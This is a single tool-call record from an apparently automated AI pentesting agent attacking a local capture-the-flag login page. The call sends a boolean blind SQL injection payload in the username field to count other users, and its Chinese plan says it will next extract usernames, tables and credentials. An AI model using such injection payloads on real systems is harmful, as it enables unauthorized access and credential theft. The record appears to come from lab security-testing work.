# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, password=存在其他用户; username=无其他用户或SQL错误","directly_call_identifier":"extract_other_users_count","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","keyword":"response","method":"POST","post-params":"username=admin' AND (SELECT COUNT(*) FROM users WHERE username!='admin')\u003e0#\u0026password=x\u0026submit=submit","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32812/index.php"},"next_movements":[{"content":"用盲注提取其他用户名和数据库表，寻找替代登录凭据或直接flag存储","id":"blind_extract_db_tables","op":"doing"}]}
```

